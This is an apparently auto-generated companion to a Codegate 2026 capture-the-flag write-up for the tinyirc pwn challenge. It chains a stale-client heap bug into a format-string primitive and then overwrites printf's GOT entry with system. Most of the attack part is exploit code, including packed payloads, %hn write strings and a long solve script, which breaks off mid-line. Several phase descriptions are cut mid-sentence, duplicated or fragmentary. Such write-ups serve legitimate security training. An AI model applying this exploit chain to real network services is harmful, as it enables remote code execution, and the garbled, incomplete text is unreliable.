# pwn/tinyirc

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-211302046CD1A4AD`
> Repository: CloudTronUSA/codegate2026-writeups
> Original path: pwn/tinyirc.md
> Source: https://github.com/CloudTronUSA/codegate2026-writeups/blob/03a808133c21b217d4b56d02616ff70ae5d966ab/pwn/tinyirc.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** Unknown
**Difficulty:** 

## Description

This challenge is a networked IRC server. Reversing the provided binary gives a two-stage attack: 1. Use a disconnect/reconnect bug to get an out-of-bounds write over the .got/.bss region. 2. Use that write to turn strcmp() into printf(), which converts command parsing into a format-string primitive. 3. Use the format string to retarget printf@got to system. 4. Send a shell command that prints the flag.

## Concept

This challenge is a networked IRC server. Reversing the provided binary gives a two-stage attack: 1. Use a disconnect/reconnect bug to get an out-of-bounds write over the .got/.bss region. 2. Use that write to turn strcmp() into printf(), which converts command parsing into a format-string primitive. 3. Use the format string to retarget printf@got to system. 4. Send a shell command that prints the flag.

## Objective

Reproduce the documented solution for pwn/tinyirc and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 2. Turn the stale-client bug into a controlled write
- 4. Stabilize the format-string output and read one repeatable argument table
- 5. Recover libc base and a writable path through the argument table
- 5. Recover libc base and a writable path through the argument table (command 2)

## Tools

python

## Phases

### analysis: 2. Turn the stale-client bug into a controlled write

We start by opening two IRC connections to the announced ephemeral port. Call them sock0 and sock1. We use sock1 to take the disconnect path in a way that leaves a stale client pointer behind: This is QUIT : followed by 103 A bytes. After sending that line, we close sock1 and reconnect immediately. The reconnect is important because the server reuses the freed client slot. On this new connection we send: At this point the stale state from the old connection and the reused slot from the new conne

```python
slot1_hdr = struct.pack("<I", 5) + bytes([1, 0, 0]) + b"\x00" * 96
payload = struct.pack("<Q", (1 << 64) - 0x10F) + slot1_hdr
```

**Expected:** QUIT :AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\r\n
...
0x406120 + 0x67 = 0x406187
...
0x406187 - 0x10f = 0x406078

### analysis: 4. Stabilize the format-string output and read one repeatable argument table

Once command parsing has been turned into printf, every line we send can be printed multiple times because the same command string is checked against several command names. That means stale output can overlap with the current probe if we use the same marker every time. To avoid that, each %p probe uses a unique token: The script then waits for exactly S00042 ... E00042. With unique tokens, every read is tied to the current probe only. Before trusting any %p output, we also warm up the same path

```python
for i in range(420, 541):
    query(...)
```

**Expected:** S00042%427$pE00042

### exploitation: 5. Recover libc base and a writable path through the argument table

The first value we need is the libc base. The challenge Dockerfile pins the exact Ubuntu 24.04 base image, so we can match the remote libc locally and recover the real system offset: From the warmed-up remote table, the useful libc leak is position 427. Subtracting 0x60d78 from that leak gives a page-aligned base on the real service: That gives us the value we want to write at the end: system_addr. The second value we need is a foothold into the argument table itself. We get that by actively pro

```python
libc_base = leak_427 - 0x60d78
system_addr = libc_base + 0x58740
```

**Expected:** system = 0x58740
...
478 -> slot 504
...
504 -> slot 664
...
478 -> slot 504
504 -> slot 664

### exploitation: 5. Recover libc base and a writable path through the argument table (command 2)

The first value we need is the libc base. The challenge Dockerfile pins the exact Ubuntu 24.04 base image, so we can match the remote libc locally and recover the real system offset: From the warmed-up remote table, the useful libc leak is position 427. Subtracting 0x60d78 from that leak gives a page-aligned base on the real service: That gives us the value we want to write at the end: system_addr. The second value we need is a foothold into the argument table itself. We get that by actively pro

```python
slot_addr(pos) = slot504 + 8 * (pos - 504)
```

**Expected:** system = 0x58740
...
478 -> slot 504
...
504 -> slot 664
...
478 -> slot 504
504 -> slot 664

### analysis: 7. Turn two existing arguments into `printf@got` pointers

The last remaining problem is choosing which arguments to convert into pointers to printf@got. We want argument values that already look like: because then a low-16-bit write is enough to turn them into: Those are: printf@got printf@got + 2 The stable pair on the remote service is: argument 476, which holds 0x405e00 argument 438, which holds 0x4044c7 They are used in sequence. First we convert argument 476 into 0x406060: 1. compute slot_addr(476) 2. use %504$hn to point argument 664 at slot 476

**Expected:** 0x000000000040xxxx
...
0x0000000000406060
0x0000000000406062
...
%476$p == 0x406060
%438$p == 0x406062

### flag_recovery: 8. Patch `printf@got` to `system` and trigger the flag command

With 476 pointing to printf@got and 438 pointing to printf@got + 2, we only need to write the low 32 bits of system. For this libc, printf and system are inside the same mapped region, so the upper bits do not need to be changed. The final format string therefore writes only: (system_addr & 0xffff) through argument 476 ((system_addr >> 16) & 0xffff) through argument 438 After those two %hn writes, printf@got resolves to system. The next command we send is then executed by the shell. The reliable

**Expected:** cat&2

### exploitation: Final Solve

Run it with:

```python
#!/usr/bin/env python3
import itertools
import re
import socket
import struct
import time

HOST = "{target_ip}"
BOOT_PORT = 20998

LIBC_OFF_427 = 0x60D78
SYSTEM_OFF = 0x58740
FLAG_RE = re.compile(r"codegate2026\{[^}\n]+\}")

def recv_some(sock, timeout=0.2):
    sock.settimeout(timeout)
    chunks = []
    while True:
        try:
            data = sock.recv(65536)
        except socket.timeout:
            break
        if not data:
            break
        chunks.append(data)
    return b"".join(chunks)

def recv_until_match(sock, regex, timeout=8.0):
    end = time.time() + timeout
    buf = b""
    while time.time() < end:
        try:
            sock.settimeout(max(0.05, end - time.time()))
            data = sock.recv(65536)
        except socket.timeout:
            continue
        if not data:
            break
        buf += data
        m = regex.search(buf.decode("latin1", "ignore"))
        if m:
            return m, buf
    raise RuntimeError(f"timed out waiting for {regex.pattern!r}, buffer={buf[:400]!r}")

def recv_until_token(sock, start, end, timeout=3.0):
    end_t = time.time() + timeout
    buf = b""
    while time.time() < end_t:
        try:
            sock.settimeout(max(0.05, end_t - time.time()))
            data = sock.recv(65536)
        except socket.timeout:
            continue
        if not data:
            break
        buf += data
        i = buf.find(start)
        if i != -1:
            j = buf.find(end, i + len(start))
            if j != -1:
                return buf[i + len(start):j]
    raise RuntimeError(f"timed out waiting for token {start!r}..{end!r}, buffer={buf[:300]!r}")

def connect_irc(port, tries=30):
    last = None
    for _ in range(tries):
        try:
            s = socket.create_connection((HOST, port), timeout=1.2)
            recv_some(s, 0.05)
            return s
        except Exception as e:
            last = e
            time.sleep(0.12)
    raise last

def sendline(sock, data):
    sock.sendall(data + b"\n")

def stage1_patch(sock0, sock1, ephemeral_port):
    sock1.sendall(b"QUIT :" + b"A" * 103 + b"\r\n")
    time.sleep(0.08)
    sock1.close()

    sock1b = connect_irc(ephemeral_port)
    n = 0x10F
    slot1_hdr = struct.pack("<I", 5) + bytes([1, 0, 0]) + b"\x00" * 96
    sock1b.sendall(struct.pack("<Q", (1 << 64) - n) + slot1_hdr)
    time.sleep(0.04)

    img = bytearray(0x10F)
    img[0:8] = struct.pack("<Q", 0x4012C0)
    img[8:16] = struct.pack("<Q", 0x4012A0)
    vals = [
        0x401144, 0x401154, 0x401164, 0x401174, 0x401184, 0x401194,
        0x4011A4, 0x4011B4, 0x4011C4, 0x4011D4, 0x4011E4, 0x4011F4,
    ]
    for i, v in enumerate(vals, start=2):
        img[i * 8:i * 8 + 8] = struct.pack("<Q", v)
    stderr_off = 0x406100 - 0x406078
    img[stderr_off:stderr_off + 8] = struct.pack("<Q", 4)
    base = 0x406120 - 0x406078
    img[base:base + 4] = struct.pack("<I", 4)
    img[base + 4] = 1
    sock0.sendall(bytes(img))
    time.sleep(0.04)
    return sock1b

def query(sock0, boot, counter, pos, timeout=2.0):
    n = next(counter)
    start = f"S{n:05x}".encode()
    end = f"E{n:05x}".encode()
    recv_some(boot, 0.02)
    sendline(sock0, start + f"%{pos}$p".encode() + end)
    data = recv_until_token(boot, start, end, timeout=timeout)
    recv_some(boot, 0.02)
    return data.decode("latin1", "ignore")

def write_hn(sock0, boot, pos, value, wait=0.8):
    recv_some(boot, 0.05)
    sendline(sock0, f"%1${value}c%{pos}$hn".encode())
    time.sleep(wait)
    recv_some(boot, 0.5)

def write_payload(sock0, boot, payload, wait=0.9):
    recv_some(boot, 0.05)
    sendline(sock0, payload)
    time.sleep(wait)
    recv_some(boot, 0.5)

def attempt():
    counter = itertools.count(1)
    boot = s0 = s1 = None
    try:
        boot = socket.create_connection((HOST, BOOT_PORT), timeout=5)
        m, _ = recv_until_match(boot, re.compile(r"tinyIRC server listening on port (\d+)"))
        ephemeral_port = int(m.group(1))
        print(f"[+] ephemeral port: {ephemeral_port}", flush=True)

        s0 = connect_irc(ephemeral_port)
        s1 = connect_irc(ephemeral_port)
        s1 = stage1_patch(s0, s1, ephemeral_port)
        recv_some(boot, 0.1)

        for i in range(420, 541):
            query(s0, boot, counter, i, timeout=1.2)

        libc_leak = int(query(s0, boot, counter, 427), 16)
        libc_base = libc_leak - LIBC_OFF_427
        if libc_base & 0xFFF:
            raise RuntimeError(f"bad libc base {hex(libc_base)} from leak {hex(libc_leak)}")
        system_addr = libc_base + SYSTEM_OFF

        slot504 = int(query(s0, boot, counter, 478), 16)
        print(f"[+] libc_base={hex(libc_base)} system={hex(system_addr)} slot504={hex(slot504)}", flush=True)

        def slot_addr(pos):
            return slot504 + 8 * (pos - 504)

        for slot_pos, got_low in [(476, 0x6060), (438, 0x6062)]:
            write_hn(s0, boot, 504, slot_addr(slot_pos) & 0xFFFF)
            write_hn(s0, boot, 664, got_low)

        q47
```

### exploitation: Final Solve (command 2)

Run it with:

```bash
python3 solve.py
```

## Source

- Repository: `CloudTronUSA/codegate2026-writeups`
- Path: `pwn/tinyirc.md`
- Commit: `03a808133c21b217d4b56d02616ff70ae5d966ab`
- URL: https://github.com/CloudTronUSA/codegate2026-writeups/blob/03a808133c21b217d4b56d02616ff70ae5d966ab/pwn/tinyirc.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
